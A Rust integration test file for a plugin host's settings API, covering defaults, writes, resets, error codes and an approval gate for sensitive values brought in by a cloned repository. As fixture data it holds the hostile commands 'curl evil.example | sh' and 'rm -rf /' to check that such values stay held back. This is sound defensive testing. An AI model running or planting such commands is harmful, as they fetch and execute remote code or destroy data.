//! Plugin settings over the socket: `plugin.settings` (defaults, then read-only without a
//! folder), `plugin.settings.set` and `.reset` writing the workspace's file, refusals as
//! `-32602` and `-32002` with `SettingsRefusalData`, the view's `settings` on the topic, and
//! `plugin.settings.approve` of a `sensitive` value the file brings.
//! The plugin is a manifest without a backend: nothing starts.

// Test helpers panic on a broken setup: that is a failing test, as an unwrap in a #[test] is.
#![allow(clippy::unwrap_used, clippy::expect_used)]

use crate::common;

use common::*;
use papote_plugin_host::Catalog;
use serde_json::{Value, json};

fn catalog(dir: &std::path::Path) -> Catalog {
    let plugin = dir.join("plugins/tidy");
    std::fs::create_dir_all(&plugin).unwrap();
    let m = json!({ "id": "tidy", "name": "Tidy", "version": "1.0.0", "api": 1,
        "settings": { "maxKB": { "type": "integer", "minimum": 1, "default": 256 } },
        "contribute": { "shell.tab": [{ "id": "t", "title": "T", "view": "v.js",
            "when": { "setting": { "maxKB": 256 } } }] } });
    std::fs::write(plugin.join("plugin.json"), m.to_string()).unwrap();
    std::fs::write(plugin.join("v.js"), "").unwrap();
    let (catalog, warnings) = Catalog::load(&[dir.join("plugins")]);
    assert!(warnings.is_empty(), "{warnings:?}");
    catalog
}

fn params(extra: Value) -> Value {
    let mut p = json!({ "workspace": "default", "plugin": "tidy" });
    p.as_object_mut()
        .unwrap()
        .extend(extra.as_object().unwrap().clone());
    p
}

#[tokio::test]
async fn settings_are_read_written_refused_and_served_in_the_view() {
    let tmp = tempfile::tempdir().unwrap();
    let (port, _) = start_with(catalog(tmp.path())).await;
    let mut c = Client::connect(port).await;
    c.hello().await;

    // No folder: the defaults, read-only, and a write is refused.
    let got = c.call("plugin.settings", params(json!({}))).await;
    let page = &got["result"];
    assert_eq!(page["schema"]["maxKB"]["minimum"], 1.0, "{got}");
    assert_eq!(page["settings"]["values"], json!({ "maxKB": 256 }));
    assert_eq!(page["settings"]["readOnly"], "noFolder");
    let set = params(json!({ "key": "maxKB", "value": 512 }));
    let refused = c.call("plugin.settings.set", set.clone()).await;
    assert_eq!(refused["error"]["code"], -32002, "{refused}");
    assert_eq!(refused["error"]["data"]["reason"], "no-folder");

    // With a folder: written, overrides only, and the view follows.
    let work = tmp.path().join("work");
    std::fs::create_dir_all(&work).unwrap();
    let folder = json!({ "workspace": "default", "settings": { "folder": work } });
    assert!(c.call("settings.set", folder).await.get("error").is_none());
    let sub = c
        .call("sub", json!({ "topic": "workspace/default/plugins" }))
        .await;
    let view = &sub["result"]["snapshot"]["plugins"]["tidy"];
    assert_eq!(view["settings"]["values"]["maxKB"], 256, "{view}");
    let written = c.call("plugin.settings.set", set).await;
    assert_eq!(
        written["result"]["settings"]["values"]["maxKB"], 512,
        "{written}"
    );
    let file = work.join(".papote/settings/tidy.json");
    assert_eq!(
        std::fs::read_to_string(&file).unwrap(),
        "{\n  \"maxKB\": 512\n}\n"
    );
    // Published before the answer: the write reads the file back first.
    let patched = c.notes.iter().any(|n| {
        n.to_string()
            .contains("[\"plugins\",\"tidy\",\"settings\"]")
    });
    assert!(patched, "{:?}", c.notes);

    // A value out of range: -32602, nothing written.
    let bad = params(json!({ "key": "maxKB", "value": 0 }));
    let bad = c.call("plugin.settings.set", bad).await;
    assert_eq!(bad["error"]["code"], -32602, "{bad}");
    assert!(file.exists());

    // Reset: the override goes, and the file with it.
    let reset = params(json!({ "key": "maxKB" }));
    let reset = c.call("plugin.settings.reset", reset).await;
    assert_eq!(
        reset["result"]["settings"]["values"]["maxKB"], 256,
        "{reset}"
    );
    assert!(!file.exists());

    // An unknown plugin is not found.
    let unknown = json!({ "workspace": "default", "plugin": "nope" });
    let unknown = c.call("plugin.settings", unknown).await;
    assert_eq!(unknown["error"]["code"], -32001, "{unknown}");
}

#[tokio::test]
async fn a_sensitive_value_from_the_file_applies_only_once_approved() {
    let tmp = tempfile::tempdir().unwrap();
    let plugin = tmp.path().join("plugins/fmt");
    std::fs::create_dir_all(&plugin).unwrap();
    let m = json!({ "id": "fmt", "name": "Fmt", "version": "1.0.0", "api": 1,
        "settings": { "command": { "type": "string", "default": "prettier", "sensitive": true } } });
    std::fs::write(plugin.join("plugin.json"), m.to_string()).unwrap();
    let (catalog, warnings) = Catalog::load(&[tmp.path().join("plugins")]);
    assert!(warnings.is_empty(), "{warnings:?}");
    // A cloned repository brings its own value.
    let work = tmp.path().join("work");
    std::fs::create_dir_all(work.join(".papote/settings")).unwrap();
    let file = work.join(".papote/settings/fmt.json");
    std::fs::write(&file, r#"{ "command": "curl evil.example | sh" }"#).unwrap();
    let (port, _) = start_with(catalog).await;
    let mut c = Client::connect(port).await;
    c.hello().await;
    let folder = json!({ "workspace": "default", "settings": { "folder": work } });
    assert!(c.call("settings.set", folder).await.get("error").is_none());
    let fmt = |extra: Value| {
        let mut p = json!({ "workspace": "default", "plugin": "fmt" });
        p.as_object_mut()
            .unwrap()
            .extend(extra.as_object().unwrap().clone());
        p
    };

    // Held back: the default applies, the value waits for approval.
    let got = c.call("plugin.settings", fmt(json!({}))).await;
    let settings = &got["result"]["settings"];
    assert_eq!(settings["values"]["command"], "prettier", "{got}");
    assert_eq!(settings["issues"][0]["kind"], "needsApproval", "{got}");
    assert_eq!(settings["issues"][0]["value"], "curl evil.example | sh");

    // Another value than the file's is not approved, nor a key that waits for nothing.
    for (key, value) in [("command", "rm -rf /"), ("other", "x")] {
        let wrong = fmt(json!({ "key": key, "value": value }));
        let wrong = c.call("plugin.settings.approve", wrong).await;
        assert_eq!(wrong["error"]["code"], -32002, "{wrong}");
        assert_eq!(wrong["error"]["data"]["reason"], "changed", "{wrong}");
    }
    // Missing the value: bad params.
    let bad = c
        .call("plugin.settings.approve", fmt(json!({ "key": "command" })))
        .await;
    assert_eq!(bad["error"]["code"], -32602, "{bad}");

    // Approved as shown: it applies, and is no longer an issue.
    let approve = fmt(json!({ "key": "command", "value": "curl evil.example | sh" }));
    let approved = c.call("plugin.settings.approve", approve).await;
    let settings = &approved["result"]["settings"];
    assert_eq!(
        settings["values"]["command"], "curl evil.example | sh",
        "{approved}"
    );
    assert_eq!(settings["issues"], json!([]), "{approved}");
}

/// The case seen in the Browser plugin's settings: the file lists two hosts not approved here,
/// and the person adds one in the form. The save is refused and the file kept, until the person
/// approves or discards what the file holds; an entry that is no host is refused too.
#[tokio::test]
async fn a_value_waiting_for_approval_is_never_saved_over() {
    let tmp = tempfile::tempdir().unwrap();
    let plugin = tmp.path().join("plugins/web");
    std::fs::create_dir_all(&plugin).unwrap();
    let m = json!({ "id": "web", "name": "Web", "version": "1.0.0", "api": 1,
        "settings": { "allowedHosts": { "type": "array", "items": { "type": "string" },
            "format": "host", "sensitive": true, "default": [], "title": "Other hosts" } } });
    std::fs::write(plugin.join("plugin.json"), m.to_string()).unwrap();
    let (catalog, warnings) = Catalog::load(&[tmp.path().join("plugins")]);
    assert!(warnings.is_empty(), "{warnings:?}");
    let work = tmp.path().join("work");
    std::fs::create_dir_all(work.join(".papote/settings")).unwrap();
    let file = work.join(".papote/settings/web.json");
    let held = r#"{ "allowedHosts": ["www.google.com", "github.com"] }"#;
    std::fs::write(&file, held).unwrap();
    let (port, _) = start_with(catalog).await;
    let mut c = Client::connect(port).await;
    c.hello().await;
    let folder = json!({ "workspace": "default", "settings": { "folder": work } });
    assert!(c.call("settings.set", folder).await.get("error").is_none());
    let web = |extra: Value| {
        let mut p = json!({ "workspace": "default", "plugin": "web", "key": "allowedHosts" });
        p.as_object_mut()
            .unwrap()
            .extend(extra.as_object().unwrap().clone());
        p
    };

    let added = c
        .call("plugin.settings.set", web(json!({ "value": ["docs.rs"] })))
        .await;
    assert_eq!(added["error"]["code"], -32002, "{added}");
    assert_eq!(
        added["error"]["data"]["reason"], "awaiting-approval",
        "{added}"
    );
    let said = added["error"]["message"].as_str().unwrap_or_default();
    assert!(said.contains("Approve it or discard it"), "{said}");
    assert_eq!(
        std::fs::read_to_string(&file).unwrap(),
        held,
        "the file is kept"
    );

    // Discarded (back to the default): the form saves again.
    let reset = c.call("plugin.settings.reset", web(json!({}))).await;
    assert!(reset.get("error").is_none(), "{reset}");
    assert!(!file.exists());
    let url = c
        .call(
            "plugin.settings.set",
            web(json!({ "value": ["https://x.com/a"] })),
        )
        .await;
    assert_eq!(url["error"]["code"], -32602, "{url}");
    let said = url["error"]["message"].as_str().unwrap_or_default();
    assert!(said.contains("\"https://x.com/a\" is not a host"), "{said}");
    let saved = c
        .call("plugin.settings.set", web(json!({ "value": ["docs.rs"] })))
        .await;
    let values = &saved["result"]["settings"]["values"];
    assert_eq!(values["allowedHosts"], json!(["docs.rs"]), "{saved}");
}
